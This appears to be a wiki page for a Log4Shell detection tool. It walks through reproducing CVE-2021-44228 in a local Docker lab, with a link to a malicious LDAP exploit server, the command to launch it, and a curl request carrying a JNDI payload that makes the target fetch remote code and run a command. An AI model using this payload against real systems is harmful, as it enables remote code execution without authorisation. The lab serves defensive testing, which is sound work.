## CVE-2021-44228

The repo (https://github.com/christophetd/log4shell-vulnerable-app) contains a Spring Boot web application which is vulnerable to the Log4Shell exploit, we will refer to this application (as well as the JNDI server) as our baseline. In order to boot this vulnerable instance, the following dependencies will be needed:<br>
## Spring Boot (Docker):
<a href="https://github.com/christophetd/log4shell-vulnerable-app/blob/main/Dockerfile">Dockerfile</a><br>
    - Log4j 2.14.1 <br>
    - JDK 1.8.0_181 <br>

## Malicious LDAP server:
This server will essentially receive LDAP requests triggered by the JNDI lookup in Spring Boot (Log4j) and promptly respond. The response is a second-stage payload that actually leads to RCE, since any type of action can be compiled as a (malicious) java class. JNDI lookups are triggered by the Log4j logger when it detects an explicit JNDI lookup command when logging occurs (`${jndi:`). Note that the type of transport protocol may vary (LDAP, RMI, ..). But _what is JNDI?_ JNDI is essentially a service that provides naming and directory functionalities for Java applications that uses a simple API-like syntax. It allows Java applications to reference remote objects by using the 'lookup' procedure.
> JNDI exploit server (baseline): <a href="http://web.archive.org/web/20211211031401/https://objects.githubusercontent.com/github-production-release-asset-2e65be/314785055/a6f05000-9563-11eb-9a61-aa85eca37c76?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAIWNJYAX4CSVEH53A%2F20211211%2Fus-east-1%2Fs3%2Faws4_request&X-Amz-Date=20211211T031401Z&X-Amz-Expires=300&X-Amz-Signature=140e57e1827c6f42275aa5cb706fdff6dc6a02f69ef41e73769ea749db582ce0&X-Amz-SignedHeaders=host&actor_id=0&key_id=0&repo_id=314785055&response-content-disposition=attachment%3B%20filename%3DJNDIExploit.v1.2.zip&response-content-type=application%2Foctet-stream">JNDIExploit</a><br>
> Other JNDI exploits will also be explored soon.

## Explotation Steps:
The figure bellow showcases the steps needed to reproduce the Log4Shell exploit. Note that in the figure we didn't specify how the information was being logged in the logger. For our baseline scenario, logging occurs from the HTTP header field `X-Api-Version`. After booting both instances, sending a JNDI lookup payload to Spring Boot will trigger the steps displayed bellow, resulting in RCE. 
<br><br>
<img src="https://raw.githubusercontent.com/WillGAndre/eLogJ/main/wiki/JNDI-lookup.png">
### Spring Boot (Log4j) Instance:<br>
> docker run --name vulnerable-app --rm -p 8080:8080 ghcr.io/christophetd/log4shell-vulnerable-app@sha256:6f88430688108e512f7405ac3c73d47f5c370780b94182854ea2cddc6bd59929
### JNDI Server:<br>
> java -jar JNDIExploit-1.2-SNAPSHOT.jar -i your-private-ip -p 8888
### Curl log:<br>
> curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://your-private-ip:1389/Basic/Command/Base64/dG91Y2ggL3RtcC9wd25lZAo=}'
### Verify code execution: <br>
> docker exec vulnerable-app ls /tmp

<br>
Since this is an introductory example, it might be beneficial to use Wireshark in tandem for better visibility. In the following page we will explain how to setup eLogJ and how to configure it to block or simply detect different steps of the Log4Shell exploit. 
